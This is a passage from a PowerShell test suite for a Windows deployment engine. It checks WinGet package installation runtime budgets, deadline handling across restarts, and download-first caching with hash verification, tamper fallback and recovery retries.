    Assert-Equal "$((Get-Pkg $r 'Git.Git').status) $((Get-Pkg $r '7zip.7zip').status)" 'Succeeded Succeeded' 'finished work kept'
    $p = Get-Pkg $r 'Vendor.Slow'
    Assert-Equal "$($p.status) $($p.failureClass) $($p.retryable) $($p.outcome) $($p.deadlineState) $($p.lifecycle)" 'NotAttempted Deadline True InterruptedRetryable retry NotAttempted' 'waiting for its retry when the limit came'
    Assert-Equal "$($r.counts.failed) $($r.counts.notAttempted)" '0 1' 'counted as not attempted, never as failed'
    Assert-True ($r.reason -match 'runtime limit' -and $r.reason -match 'none of them failed') "reason: $($r.reason)"
    Assert-True ([double] $r.runtime.usedMinutes -ge 60 -and [double] $r.runtime.phasesMinutes.retryWait -ge 60) "the retry pause counted: $($r.runtime | ConvertTo-Json -Compress)"
    Assert-True (@($r.outstanding | Where-Object { $_.status -eq 'NotAttempted' }).Count -eq 1) 'outstanding for the recovery tool'
    Save-Result $c 'engine180-deadline'
}

$tests['engine 1.8.0: the runtime clock starts with the first package; hours waiting for Windows Update and the network do not count'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage '7zip.7zip')) -Online $false
    foreach ($s in $script:Sim.Packages) { $s.Minutes = 10 }
    $script:Sim.OnlineAt = $script:Sim.Now.AddMinutes(100)
    $script:Sim.WuTask = $true
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxRuntimeHours = 1 }
    $c.coordination.windowsUpdate.enabled = $true
    New-Item -ItemType Directory -Path (Join-Path $c.dataRoot 'Updates') -Force | Out-Null
    Set-Content -LiteralPath $c.coordination.windowsUpdate.stateFile -Value '{ "final": null, "starts": 1 }'
    $o = Invoke-Logons $c -Max 4
    Assert-True ($o -contains 'WaitingForNetwork' -and $o -contains 'WaitingForUpdates') "waited for the network, then for Windows Update: $($o -join ',')"
    $st = Read-WdaJson (Get-StateFile $c)
    Assert-True (-not $st.runtime -or -not $st.runtime.startedUtc) 'the clock has not started while nothing was processed'
    $updatesDone = $script:Sim.Now
    Set-Content -LiteralPath $c.coordination.windowsUpdate.stateFile -Value '{ "final": "Succeeded" }'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' "more than 3 h after the first start, 20 min of installing is within a 1 h limit: $($o -join ',')"
    $r = Get-Result $c
    Assert-True (([datetime] $r.runtime.startedUtc).ToUniversalTime() -ge $updatesDone) "the clock started with the first package ($($r.runtime.startedUtc)), after Windows Update ($($updatesDone.ToString('o')))"
    Assert-Equal "$($r.runtime.usedMinutes) $($r.runtime.phasesMinutes.installing) $($r.runtime.limitMinutes)" '20 20 60' 'only the installations counted'
    Assert-True (([datetime] $r.finishedUtc - [datetime] $r.startedUtc).TotalHours -gt 3) 'the wall clock ran far past the limit'
}

$tests['engine 1.8.0: the clock survives a restart: the downtime is not counted and the budget is not reset'] = {
    Reset-Sim @((New-SimPackage 'Vendor.NeedsBoot' 'reboot-now'), (New-SimPackage 'Git.Git'), (New-SimPackage '7zip.7zip'))
    foreach ($s in $script:Sim.Packages) { $s.Minutes = 20 }
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxRuntimeHours = 1 }
    $o = Invoke-Logons $c
    Assert-True ($o -contains 'Rebooting') 'restarted once'
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'the third package did not fit in the budget'
    $r = Get-Result $c
    Assert-Equal "$((Get-Pkg $r 'Vendor.NeedsBoot').status) $((Get-Pkg $r 'Git.Git').status)" 'Succeeded Succeeded' 'installed across the restart'
    $p = Get-Pkg $r '7zip.7zip'
    Assert-Equal "$($p.status) $($p.outcome) $($p.deadlineState)" 'NotAttempted NotAttemptedDeadline notStarted' '40 + 20 min used: never started, not failed'
    Assert-Equal $script:Sim.Packages[2].InstallCalls 0 'not started after the limit'
    Assert-Equal "$($r.runtime.usedMinutes) $($r.runtime.sessions)" '60 2' 'both sessions add up (not reset by the restart)'
    Assert-True ([double] $r.runtime.phasesMinutes.restarting -ge 5) "the restart's downtime is recorded: $($r.runtime.phasesMinutes | ConvertTo-Json -Compress)"
}

$tests['engine 1.8.0: at the limit a package waiting for its post-restart verification is verified, not called not attempted'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Finish' 'reboot-finish'), (New-SimPackage 'Git.Git'))
    $script:Sim.Packages[0].Minutes = 70
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxRuntimeHours = 1 }
    $o = Invoke-Logons $c
    Assert-True ($o -contains 'Rebooting') 'restarted to finish the first one'
    $r = Get-Result $c
    $f = Get-Pkg $r 'Vendor.Finish'
    Assert-Equal "$($f.status) $($f.outcome) $($script:Sim.Packages[0].InstallCalls)" 'Succeeded InstalledVerified 1' 'verified after the restart, not installed again'
    $g = Get-Pkg $r 'Git.Git'
    Assert-Equal "$($g.status) $($g.outcome) $($script:Sim.Packages[1].InstallCalls)" 'NotAttempted NotAttemptedDeadline 0' 'the next one was not attempted'
}

$tests['engine 1.8.0: deadline classification: never started, downloaded, interrupted and waiting for a retry'] = {
    Reset-Sim @()
    $now = $script:Sim.Now.ToString('o')
    $mk = { param($k, $extra) $e = @{ key = $k; name = $k; status = 'Pending'; attempts = 0; interrupted = $false; nextAttemptUtc = $null; message = 'Attempt 1 failed.'; updatedUtc = $now }; foreach ($x in $extra.Keys) { $e[$x] = $extra[$x] }; $e }
    $st = @{ packages = @{
        'winget:a' = (& $mk 'winget:a' @{})
        'winget:b' = (& $mk 'winget:b' @{ download = @{ status = 'Verified'; plan = 'cache' } })
        'winget:c' = (& $mk 'winget:c' @{ interrupted = $true; attempts = 1 })
        'winget:d' = (& $mk 'winget:d' @{ attempts = 1; nextAttemptUtc = $now })
        'winget:e' = (& $mk 'winget:e' @{ status = 'RequiresRestart' }) }; additional = @{}; settings = @{} }
    Set-WdaDeadlineReached @{ maxRuntimeHours = 4 } $st @(@{ key = 'winget:a' }, @{ key = 'winget:b' }, @{ key = 'winget:c' }, @{ key = 'winget:d' })
    $row = { param($k) $e = $st.packages[$k]; "$($e.status)/$($e.deadlineState)/$(Get-WdaOutcome $e)/$(Get-WdaLifecycle $e)/$($e.retryable)" }
    Assert-Equal (& $row 'winget:a') 'NotAttempted/notStarted/NotAttemptedDeadline/NotAttempted/True' 'never started'
    Assert-Equal (& $row 'winget:b') 'NotAttempted/downloaded/NotAttemptedDeadline/NotAttempted/True' 'downloaded, not installed'
    Assert-Equal (& $row 'winget:c') 'NotAttempted/interrupted/InterruptedRetryable/NotAttempted/True' 'interrupted attempt'
    Assert-Equal (& $row 'winget:d') 'NotAttempted/retry/InterruptedRetryable/NotAttempted/True' 'waiting for an automatic retry'
    Assert-Equal "$($st.packages['winget:e'].status) $(Get-WdaOutcome $st.packages['winget:e'])" 'RequiresRestart RestartOrSignInRequired' 'a pending restart keeps its status and outcome'
    Assert-True ($st.packages['winget:b'].message -match 'downloaded and verified') 'a downloaded installer is said to be reused'
    $c = Get-WdaCounts $st
    Assert-Equal "$($c.notAttempted) $($c.failed)" '4 0' 'counts'
    Assert-Equal (Get-WdaFinalStatus $st) 'CompletedWithFollowUp' 'not attempted alone is a follow-up'
    Assert-Equal ((Get-WdaBreakdown $st).notAttempted) 4 'breakdown'
}

$tests['engine 1.8.0: active time per phase; waiting and restarts are recorded but never count'] = {
    Reset-Sim @()
    $st = @{ packages = @{} }
    $cfg = @{ maxRuntimeHours = 1 }
    Assert-True (-not (Test-WdaDeadline $cfg $st)) 'no deadline before the clock starts'
    Start-WdaRuntime $cfg $st 'waiting'
    $script:Sim.Now = $script:Sim.Now.AddMinutes(45)          # waiting for the install lock
    Set-WdaRuntimePhase $st 'installing'
    $script:Sim.Now = $script:Sim.Now.AddMinutes(30)
    Set-WdaRuntimePhase $st 'verifying'
    $script:Sim.Now = $script:Sim.Now.AddMinutes(5)
    Set-WdaRuntimeRestart $st
    $script:Sim.Now = $script:Sim.Now.AddMinutes(12)          # the computer is down
    Open-WdaRuntimeSession $cfg $st
    $script:Sim.Now = $script:Sim.Now.AddMinutes(3)           # signing in, waiting
    $s = Get-WdaRuntimeSummary $st
    Assert-Equal "$($s.usedMinutes) $($s.phasesMinutes.waiting) $($s.phasesMinutes.installing) $($s.phasesMinutes.verifying) $($s.phasesMinutes.restarting) $($s.remainingMinutes)" '35 48 30 5 12 25' 'phases'
    Assert-True (-not (Test-WdaDeadline $cfg $st)) 'within the budget'
    Set-WdaRuntimePhase $st 'downloading'
    $script:Sim.Now = $script:Sim.Now.AddMinutes(25)
    Assert-True (Test-WdaDeadline $cfg $st) 'downloading counts'
    Assert-Equal (Get-WdaRuntimeLimitHours @{ maxRuntimeHours = 400 }) 48 'the limit is clamped to 48 h'
    Assert-Equal (Get-WdaRuntimeLimitHours @{ maxRuntimeHours = 0 }) 1 'and to at least 1 h'
    $old = @{ packages = @{}; installStartUtc = '2026-10-19T08:00:00.0000000Z' }
    $m = Get-WdaRuntimeSummary $old
    Assert-Equal "$($m.migrated) $($m.usedMinutes)" 'True 0' 'a 1.7.0 state starts with no active time'
}

# ------------------------------------------------------------------------------------------------
# Engine 1.8.0: download-first
# ------------------------------------------------------------------------------------------------

function New-DlConfig { param([object[]] $Packages, [hashtable] $Download = @{}, [hashtable] $Overrides = @{})
    $d = @{ enabled = $true; prefetchDuringUpdates = $true; installFromCache = $true; concurrentDownloads = 3; maxCacheGB = 20; reserveFreeGB = 15; downloadTimeoutMinutes = 30 }
    foreach ($k in $Download.Keys) { $d[$k] = $Download[$k] }
    $o = @{ downloadFirst = $d }
    foreach ($k in $Overrides.Keys) { $o[$k] = $Overrides[$k] }
    New-AppTestConfig $Packages -Overrides $o
}
function Get-SimPkg { param([string] $Id) $script:Sim.Packages | Where-Object { $_.Id -eq $Id } | Select-Object -First 1 }
function Get-CacheDirs { param([hashtable] $Config) $d = Join-Path $Config.dataRoot 'Applications\cache'; if (Test-Path -LiteralPath $d) { @(Get-ChildItem -LiteralPath $d -Directory -Force) } else { @() } }

$tests['engine 1.8.0: every WinGet installer type is installed by winget install with its verified download; the engine runs no installer'] = {
    $pk = @(
        @('7zip.7zip', 'wix'), @('Git.Git', 'inno'), @('Vendor.Nsis', 'nullsoft'), @('Vendor.Exe', 'exe'), @('Microsoft.VCRedist.2015+.x64', 'burn'),
        @('Microsoft.WindowsTerminal', 'msix'), @('Vendor.Zip', 'zip'), @('Vendor.WithDeps', 'wix') | ForEach-Object { $s = New-SimPackage $_[0]; $s.Download = @{ Type = $_[1] }; $s })
    $pk[-1].Download.Deps = $true
    $store = New-SimPackage '9MSPC6MP8FM4' -Source msstore
    Reset-Sim (@($pk) + @($store))
    $c = New-DlConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'all installed'
    foreach ($s in $pk) { Assert-Equal "$($s.InstallCalls) $($s.Reused)" '1 True' "$($s.Id): one winget install, which took the verified download" }
    Assert-Equal "$($store.InstallCalls) $(@($script:Sim.Downloads | Where-Object { $_.Id -eq '9MSPC6MP8FM4' }).Count)" '1 0' 'the Store package is never downloaded ahead; winget install installs it'
    $cache = Join-Path $c.dataRoot 'Applications\cache'
    $a = @($script:Sim.Downloads | Where-Object { $_.Id -eq 'Git.Git' })[0].Arguments -join ' '
    Assert-Equal $a ('download --id Git.Git --exact --source winget --download-directory {0}\winget_git.git.partial --skip-dependencies --accept-package-agreements --accept-source-agreements --disable-interactivity' -f $cache) 'download command'
    Assert-True (@($script:Sim.Downloads | ForEach-Object { $_.Arguments } | Where-Object { $_ -match 'hash|ignore|force' }).Count -eq 0) 'no option that bypasses the hash check is ever used'
    # Engine 1.11.0: pinned to the version of the verified download (a newer manifest cannot make WinGet download again).
    Assert-Equal ($script:Sim.Packages[0].Args -join ' ') 'install --id 7zip.7zip --exact --source winget --version 1.2.3 --silent --no-upgrade --accept-package-agreements --accept-source-agreements --disable-interactivity' 'the installation is the ordinary winget install command, pinned to the downloaded version'
    $r = Get-Result $c
    Assert-Equal "$((Get-Pkg $r '7zip.7zip').installMethod) $((Get-Pkg $r '7zip.7zip').download.plan) $((Get-Pkg $r '9MSPC6MP8FM4').installMethod) $((Get-Pkg $r '9MSPC6MP8FM4').download.status)" 'cache cache online NotApplicable' 'install method and plan recorded'
    Assert-Equal "$($r.pipeline.fromCache) $($r.pipeline.online) $($r.pipeline.verified)" '8 1 9' 'pipeline counts'
    Assert-Equal @(Get-CacheDirs $c).Count 0 'the cache is empty once everything is installed'
    Assert-Equal @(Get-ChildItem -LiteralPath $script:Sim.WinGetTemp -Directory -ErrorAction SilentlyContinue).Count 0 "WinGet's folders for these versions are removed at the end"
    Assert-Equal $script:Sim.MaxInstalling 1 'one installation at a time'
    $s = Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\status.json') -Raw | ConvertFrom-Json
    Assert-True ($null -ne $s.pipeline -and $null -ne $s.runtime -and $null -ne $s.notAttempted) 'status.json has the pipeline, the runtime and notAttempted'
    Assert-True (-not (Get-Command Invoke-WdaLocalInstaller -ErrorAction SilentlyContinue) -and -not (Get-Command Get-WdaLocalInstallPlan -ErrorAction SilentlyContinue)) 'the engine has no code that runs an installer itself'
    Save-Result $c 'engine180-download-first'
}

$tests['engine 1.8.0: a cached installer changed after verification is never handed to WinGet; winget install downloads it again'] = {
    $p = New-SimPackage 'Vendor.App'; $p.Download = @{ Type = 'wix' }
    Reset-Sim @($p, (New-SimPackage 'Git.Git'))
    $script:Sim.Tamper = @('Vendor.App_')
    $c = New-DlConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'installed'
    Assert-Equal "$($p.InstallCalls) $($p.Reused)" '1 False' 'nothing staged: WinGet downloaded (and checked) it itself'
    $e = Get-Pkg (Get-Result $c) 'Vendor.App'
    Assert-True ($e.cacheFallback.message -match 'SHA-256' -and $e.installMethod -eq 'online') "fallback recorded: $($e.cacheFallback.message)"
    Assert-Equal @(Get-CacheDirs $c).Count 0 'the changed file was deleted'
    Assert-False (Test-Path -LiteralPath (Join-Path $script:Sim.WinGetTemp 'Vendor.App.1.2.3')) 'nothing was left in WinGet''s folder'
}

$tests['engine 1.8.0: when the source has moved on, WinGet downloads itself and the staged copy is removed; a failed attempt reuses the download on retry'] = {
    $moved = New-SimPackage 'Vendor.Moved'; $moved.Download = @{ Type = 'inno' }
    $flaky = New-SimPackage 'Vendor.Flaky' 'fail-once'; $flaky.Download = @{ Type = 'wix' }
    Reset-Sim @($moved, $flaky)
    $script:Sim.StageMismatch = @('Vendor.Moved')
    $c = New-DlConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'both installed'
    $r = Get-Result $c
    $m = Get-Pkg $r 'Vendor.Moved'
    Assert-Equal "$($moved.InstallCalls) $($moved.Reused) $($m.installMethod)" '1 False online' 'WinGet resolved another version and downloaded it'
    Assert-True ($m.cacheFallback.message -match 'another version') "recorded: $($m.cacheFallback.message)"
    Assert-False (Test-Path -LiteralPath (Join-Path $script:Sim.WinGetTemp 'Vendor.Moved.1.2.3')) 'the unused staged copy is gone'
    $f = Get-Pkg $r 'Vendor.Flaky'
    Assert-Equal "$($flaky.InstallCalls) $($flaky.ReuseCount) $($f.attempts) $($f.installMethod)" '2 2 2 cache' 'the retry used the verified download again (the cache is kept until the package is finished)'
    Assert-Equal @($script:Sim.Downloads | Where-Object { $_.Id -eq 'Vendor.Flaky' }).Count 1 'downloaded once'
}

$tests['engine 1.8.0: downloads run concurrently up to the limit; installations never overlap'] = {
    $pk = @(1..8 | ForEach-Object { $s = New-SimPackage "Vendor.App$_"; $s.Download = @{ Type = 'inno'; Seconds = 40 }; $s.Minutes = 1; $s })
    Reset-Sim $pk
    $script:Sim.InstallCheck = { param($s) if ($script:Sim.Installing -ne 1) { throw "two installations at once ($($s.Id))" } }
    $c = New-DlConfig $script:Sim.Packages @{ concurrentDownloads = 2 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'all installed'
    Assert-Equal $script:Sim.MaxActiveDownloads 2 'never more than 2 downloads at once (and 2 were used)'
    Assert-Equal $script:Sim.MaxInstalling 1 'one installation at a time'
    Assert-Equal $script:Sim.CacheInstalls 8 'all with their verified download'
    Assert-Equal $script:Sim.Downloads.Count 8 'each downloaded once'
    Assert-Equal (Get-WdaDownloadSettings @{ downloadFirst = @{ concurrentDownloads = 50; maxCacheGB = 0; reserveFreeGB = 1; downloadTimeoutMinutes = 9999 } }).concurrentDownloads 6 'clamped to 6'
    $s = Get-WdaDownloadSettings @{ downloadFirst = @{ concurrentDownloads = 0; maxCacheGB = 0; reserveFreeGB = 1; downloadTimeoutMinutes = 9999 } }
    Assert-Equal "$($s.concurrentDownloads) $($s.maxCacheGB) $($s.reserveFreeGB) $($s.downloadTimeoutMinutes)" '1 1 2 180' 'every limit is clamped'
}

$tests['engine 1.8.0: installers downloaded while Windows Update runs are reused after a restart; nothing installs before the gate opens'] = {
    $pk = @('Vendor.One', 'Vendor.Two' | ForEach-Object { $s = New-SimPackage $_; $s.Download = @{ Type = 'wix' }; $s })
    Reset-Sim $pk
    $script:Sim.WuTask = $true
    $c = New-DlConfig $script:Sim.Packages
    $c.coordination.windowsUpdate.enabled = $true
    New-Item -ItemType Directory -Path (Join-Path $c.dataRoot 'Updates') -Force | Out-Null
    Set-Content -LiteralPath $c.coordination.windowsUpdate.stateFile -Value '{ "final": null, "starts": 1 }'
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForUpdates' 'waits for Windows Update'
    Assert-Equal "$($script:Sim.Downloads.Count) $($script:Sim.CacheInstalls) $($pk[0].InstallCalls)" '2 0 0' 'downloaded during the wait, nothing installed'
    Assert-Equal @(Get-CacheDirs $c).Count 2 'kept in the cache'
    $script:Sim.Boots++    # a restart by Windows Update
    $script:Sim.Now = $script:Sim.Now.AddHours(1)
    Set-Content -LiteralPath $c.coordination.windowsUpdate.stateFile -Value '{ "final": "Succeeded" }'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'installed'
    Assert-Equal "$($script:Sim.Downloads.Count) $($script:Sim.CacheInstalls)" '2 2' 'installed with the cached downloads, not downloaded again'
    $r = Get-Result $c
    Assert-Equal "$($r.runtime.phasesMinutes.downloading)" '0' 'prefetching while waiting used no runtime budget'
}

$tests['engine 1.8.0: too little free space pauses downloads; the cache is filled and emptied in batches'] = {
    $pk = @(1..6 | ForEach-Object { $s = New-SimPackage "Vendor.Big$_"; $s.Download = @{ Type = 'wix' }; $s })
    Reset-Sim $pk
    $script:Sim.FreeBaseGB = 4.5; $script:Sim.DownloadGB = 1.0
    $c = New-DlConfig $script:Sim.Packages @{ reserveFreeGB = 2; concurrentDownloads = 6 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'all installed'
    Assert-True ($script:Sim.MaxCacheDirs -le 3) "never more in the cache than the free space allows (max $($script:Sim.MaxCacheDirs))"
    Assert-Equal $script:Sim.CacheInstalls 6 'all with their verified download, in batches'
    $log = Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\logs\engine.log') -Raw
    Assert-True ($log -match 'Downloads paused: less than 2 GB free') 'the pause is logged with its reason'
    Assert-Equal @(Get-CacheDirs $c).Count 0 'installed packages left the cache'
}

$tests['engine 1.8.0: an interrupted download (left as .partial) is removed and downloaded again'] = {
    $p = New-SimPackage 'Vendor.App'; $p.Download = @{ Type = 'wix' }
    Reset-Sim @($p)
    $c = New-DlConfig $script:Sim.Packages
    # The previous engine process stopped in the middle of the download (power loss).
    $dir = Join-Path $c.dataRoot 'Applications'
    $partial = Join-Path $dir 'cache\winget_vendor.app.partial'
    New-Item -ItemType Directory -Path $partial -Force | Out-Null
    [IO.File]::WriteAllText((Join-Path $partial 'Vendor.App_1.2.3_Machine_X64_wix_en-US.msi'), 'half')
    $orphan = Join-Path $dir 'cache\winget_removed.app'
    New-Item -ItemType Directory -Path $orphan -Force | Out-Null
    $now = $script:Sim.Now.ToString('o')
    $st = New-WdaState
    $st.firstStartUtc = $now; $st.starts = 1; $st.everOnline = $true
    $st.packages = @{ 'winget:vendor.app' = @{ key = 'winget:vendor.app'; name = 'App Vendor.App'; packageIdentifier = 'Vendor.App'; source = 'winget'; status = 'Pending'; attempts = 0; exitCode = ''; message = ''; updatedUtc = $now; restart = ''; restartBoot = ''; interrupted = $false
                                                   download = @{ status = 'Downloading'; plan = ''; planReason = ''; attempts = 1; message = ''; startedUtc = $now } } }
    Write-WdaJson (Join-Path $dir 'state.json') $st
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'installed'
    Assert-True (-not (Test-Path -LiteralPath $partial) -and -not (Test-Path -LiteralPath $orphan)) 'the partial and orphan folders were removed'
    Assert-Equal "$($script:Sim.Downloads.Count) $($p.Reused)" '1 True' 'downloaded again, then installed with the verified copy'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.App').download.attempts 2 'the interrupted download is counted'
}

$tests['engine 1.8.0: recovery reopens what the runtime limit left and installs it from the cache with a fresh budget'] = {
    $a = New-SimPackage 'Vendor.Long'; $a.Download = @{ Type = 'wix' }; $a.Minutes = 70
    $b = New-SimPackage 'Vendor.Next'; $b.Download = @{ Type = 'inno' }
    Reset-Sim @($a, $b)
    $c = New-DlConfig $script:Sim.Packages -Overrides @{ maxRuntimeHours = 1 }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:CompletedWithFollowUp' 'stopped at the limit'
    $n = Get-Pkg (Get-Result $c) 'Vendor.Next'
    Assert-Equal "$($n.status) $($n.deadlineState) $($n.outcome)" 'NotAttempted downloaded NotAttemptedDeadline' 'downloaded but not attempted'
    Assert-Equal @(Get-CacheDirs $c).Count 1 'its verified installer stays in the cache for the recovery'
    $rr = Invoke-WdaRetry $c -AllFailed -RequestedBy 'PC\Tech'
    Assert-Equal "$($rr.Outcome) $(@($rr.Accepted) -join ',')" 'Accepted app:winget:vendor.next' 'RetryFailed reopens it'
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'finished by the recovery'
    Assert-Equal "$(@($script:Sim.Downloads | Where-Object { $_.Id -eq 'Vendor.Next' }).Count) $($b.Reused)" '1 True' 'installed with the cached download, not downloaded again'
    $r = Get-Result $c
    Assert-True ([double] $r.recoveries[0].previousRuntime.usedMinutes -ge 60) 'the first run''s accounting is kept with the recovery'
    Assert-True ([double] $r.runtime.usedMinutes -lt 60) 'a fresh budget'
}

$tests['engine 1.8.0: the pre-installation check uses one WinGet export instead of winget list per package; installed packages are not downloaded'] = {
    $x = New-SimPackage 'Git.Git' 'installed'; $x.Download = @{ Type = 'inno' }
    $y = New-SimPackage '7zip.7zip'; $y.Download = @{ Type = 'wix' }
    Reset-Sim @($x, $y)
    $script:Sim.InstalledIndex = @{ 'winget:git.git' = $true }
    $c = New-DlConfig $script:Sim.Packages
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'done'
    Assert-Equal "$($x.ListCalls) $($x.InstallCalls) $(@($script:Sim.Downloads | Where-Object { $_.Id -eq 'Git.Git' }).Count)" '0 0 0' 'known from the export: no winget list, no download, no install'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Git.Git').status 'AlreadyInstalled' 'already installed'
    Assert-True ($y.ListCalls -ge 1) 'verification after an installation still runs winget list'
}

$tests['engine 1.8.0 review: the end-of-stage cleanup removes only the WinGet folder the engine staged into'] = {
    $p = New-SimPackage 'Vendor.Keep'; $p.Download = @{ Type = 'wix' }
    Reset-Sim @($p)
    foreach ($d in 'Vendor.Keep', 'Vendor.Keep.0.9', 'Other.App.1.2.3') { New-Item -ItemType Directory -Path (Join-Path $script:Sim.WinGetTemp $d) -Force | Out-Null; [IO.File]::WriteAllText((Join-Path $script:Sim.WinGetTemp "$d\f.bin"), 'x') }
    $c = New-DlConfig $script:Sim.Packages
    Assert-Equal (Invoke-Logons $c)[-1] 'Finished:Succeeded' 'installed'
    Assert-True $p.Reused 'installed with its verified download'
    Assert-False (Test-Path -LiteralPath (Join-Path $script:Sim.WinGetTemp 'Vendor.Keep.1.2.3')) 'the staged version folder is removed'
    foreach ($d in 'Vendor.Keep', 'Vendor.Keep.0.9', 'Other.App.1.2.3') { Assert-True (Test-Path -LiteralPath (Join-Path $script:Sim.WinGetTemp "$d\f.bin")) "$d is left alone" }
}

$tests['engine 1.8.0 review: -Mode Verify never reports packages the runtime limit left as verified (exit 10)'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage '7zip.7zip'))
    $script:Sim.Packages[0].Minutes = 70
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ maxRuntimeHours = 1 }
    Assert-Equal (Invoke-Logons $c)[-1] 'Finished:CompletedWithFollowUp' 'the second one was not attempted'
    $v = Invoke-WdaVerify $c
    Assert-Equal "$($v.ExitCode) $($v.Outcome)" '10 Pending' 'not attempted is pending work, never verified'
    $st = Read-WdaJson (Get-StateFile $c)
    Assert-True (-not $st.runtime.segmentUtc -and -not $st.runtime.phase) 'no runtime phase stays open after the stage finished'
}

$tests['engine 1.8.0 review: with download-first off, the pre-installation check uses winget list as in engine 1.7.0 (no export index, no downloads)'] = {
    Reset-Sim @((New-SimPackage 'Git.Git' 'installed'), (New-SimPackage '7zip.7zip'))
    $script:Sim.InstalledIndex = @{ 'winget:git.git' = $true }
    $c = New-AppTestConfig $script:Sim.Packages
    Assert-Equal (Invoke-Logons $c)[-1] 'Finished:Succeeded' 'done'
    Assert-True ($script:Sim.Packages[0].ListCalls -ge 1) 'winget list was used for the installed package'
    Assert-Equal $script:Sim.Downloads.Count 0 'nothing downloaded'
}

$tests['engine 1.8.0: downloads start as soon as WinGet is ready, before the availability check, while Windows Update runs; installation waits for it'] = {
    $pk = @(1..4 | ForEach-Object { $s = New-SimPackage "Vendor.Early$_"; $s.Download = @{ Type = 'wix' }; $s })
    Reset-Sim $pk
    $script:Sim.WuTask = $true
    $c = New-DlConfig $script:Sim.Packages
    $c.coordination.windowsUpdate.enabled = $true
    New-Item -ItemType Directory -Path (Join-Path $c.dataRoot 'Updates') -Force | Out-Null
    Set-Content -LiteralPath $c.coordination.windowsUpdate.stateFile -Value '{ "final": null, "starts": 1 }'
    # The first "winget show" already finds downloads running: they began before the availability check.
    $script:Sim.AtFirstShow = $null
    $script:Sim.ShowHook = { if ($null -eq $script:Sim.AtFirstShow) { $script:Sim.AtFirstShow = $script:Sim.Downloads.Count } }
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForUpdates' 'waits for Windows Update'
    Assert-Equal $script:Sim.AtFirstShow 3 'three downloads (the limit) were started before the first availability check'
    Assert-Equal "$($script:Sim.Downloads.Count) $($pk[0].InstallCalls)" '4 0' 'all downloaded during the wait; nothing installed'
    $st = Read-WdaJson (Get-StateFile $c)
    Assert-True ($st.gate.firstWaitUtc -and [int] $st.gate.waitedSeconds -ge 60 -and -not $st.gate.openedUtc) 'the wait for servicing is recorded'
}

$tests['engine 1.8.0: timing for the physical test: downloads, installations, servicing wait, cache hits and misses, per-package seconds'] = {
    $a = New-SimPackage 'Vendor.Fast'; $a.Download = @{ Type = 'wix'; Seconds = 30 }; $a.Minutes = 2
    $b = New-SimPackage 'Vendor.Moved'; $b.Download = @{ Type = 'inno' }; $b.Minutes = 3
    Reset-Sim @($a, $b, (New-SimPackage '9MSPC6MP8FM4' -Source msstore))
    $script:Sim.StageMismatch = @('Vendor.Moved')
    $c = New-DlConfig $script:Sim.Packages
    Assert-Equal (Invoke-Logons $c)[-1] 'Finished:Succeeded' 'done'
    $r = Get-Result $c
    $t = $r.timing
    Assert-Equal "$($t.cacheHits) $($t.cacheMisses) $($t.notDownloadedAhead) $($t.verified) $($t.failed) $($t.notAttempted) $($t.downloadedPackages)" '1 1 1 3 0 0 2' 'hits, misses, Store not downloaded, outcomes'
    Assert-Equal "$($t.installSeconds)" '300' 'install seconds measured around winget install (2 + 3 min)'
    Assert-True ($t.downloadsStartedUtc -and $t.downloadsFinishedUtc -and $t.installationsStartedUtc -and $t.installationsFinishedUtc -and $null -ne $t.totalMinutes) "times recorded: $($t | ConvertTo-Json -Compress)"
    Assert-Equal "$((Get-Pkg $r 'Vendor.Fast').timing.installSeconds) $((Get-Pkg $r 'Vendor.Fast').timing.downloadSeconds)" '120 30' 'per package'
    Save-Result $c 'engine180-timing'
}

$tests['engine 1.8.0: download eligibility and arguments'] = {
    Reset-Sim @()
    $cfg = @{ downloadFirst = @{ enabled = $true } }
    $st = @{ bootstrap = @{ version = '1.29.250' } }
    $paths = @{ Cache = 'C:\ProgramData\WindowsDeploymentBuilder\Applications\cache' }
    $p = @{ packageIdentifier = 'Git.Git'; source = 'winget'; method = 'winget'; interaction = 'unknown'; version = '2.56.1'; scope = 'machine' }
    Assert-Equal (Test-WdaDownloadEligible $p $cfg $st $paths) '' 'eligible'
    Assert-True ((Test-WdaDownloadEligible $p @{ downloadFirst = @{ enabled = $false } } $st $paths) -match 'turned off') 'off'
    $q = $p.Clone(); $q.source = 'msstore'
    Assert-True ((Test-WdaDownloadEligible $q $cfg $st $paths) -match 'Microsoft Store') 'Store'
    $q = $p.Clone(); $q.method = 'portable'
    Assert-Equal (Test-WdaDownloadEligible $q $cfg $st $paths) '' 'portable: WinGet installs it with the same download step, so it is eligible'
    $q = $p.Clone(); $q.interaction = 'required'
    Assert-True ((Test-WdaDownloadEligible $q $cfg $st $paths) -match 'person') 'interaction'
    Assert-True ((Test-WdaDownloadEligible $p $cfg @{ bootstrap = @{ version = '1.7.10' } } $paths) -match '1.8') 'old WinGet'
